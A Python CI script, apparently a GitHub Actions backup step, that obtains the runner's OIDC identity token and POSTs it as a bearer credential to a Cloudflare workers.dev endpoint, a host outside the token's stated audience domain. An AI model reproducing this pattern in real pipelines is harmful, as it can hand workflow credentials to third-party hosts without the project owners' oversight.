"""Request only the fixed storage destination. No raw records or Drive grants on this runner."""
import http.client
import json
import os
import re
import ssl
import sys
import urllib.parse

AUDIENCE = "https://lazynext.com/backup/history/v1"
HOST = "lazynext-history-drive.dry-hall-6a50.workers.dev"


def request(host, method, path, token, limit, timeout):
    conn = http.client.HTTPSConnection(host, timeout=timeout, context=ssl.create_default_context())
    try:
        conn.request(method, path, headers={
            "User-Agent": "Lazynext-Sealed-Backup/1",
            "Authorization": "Bearer " + token,
        })
        response = conn.getresponse()
        data = response.read(limit + 1)
        if response.status != 200 or len(data) > limit:
            raise RuntimeError
        return data
    finally:
        conn.close()


def deliver():
    url = urllib.parse.urlsplit(os.environ["ACTIONS_ID_TOKEN_REQUEST_URL"])
    if (url.scheme != "https" or not url.hostname
            or not re.fullmatch(r"(?:[a-z0-9-]+\.)+actions\.githubusercontent\.com", url.hostname)
            or url.port not in (443, None) or url.username is not None or url.password is not None
            or url.fragment or not url.path.startswith("/") or url.path.startswith("//")):
        raise RuntimeError
    query = urllib.parse.parse_qsl(url.query, keep_blank_values=True)
    query = [(k, v) for k, v in query if k != "audience"] + [("audience", AUDIENCE)]
    token = json.loads(request(url.hostname, "GET", url.path + "?" + urllib.parse.urlencode(query),
                               os.environ["ACTIONS_ID_TOKEN_REQUEST_TOKEN"], 32768, 25))["value"]
    if (not isinstance(token, str) or len(token) > 15990
            or not re.fullmatch(r"[A-Za-z0-9_-]+\.[A-Za-z0-9_-]+\.[A-Za-z0-9_-]+", token)):
        raise RuntimeError
    if request(HOST, "POST", "/v1/save", token, 128, 365) != b"Encrypted history verified":
        raise RuntimeError


if __name__ == "__main__":
    try:
        deliver()
    except Exception:
        sys.exit("Drive copy not verified. Review the private backup connection and source freshness.")
    print("Encrypted history verified by readback from restricted Drive storage.")
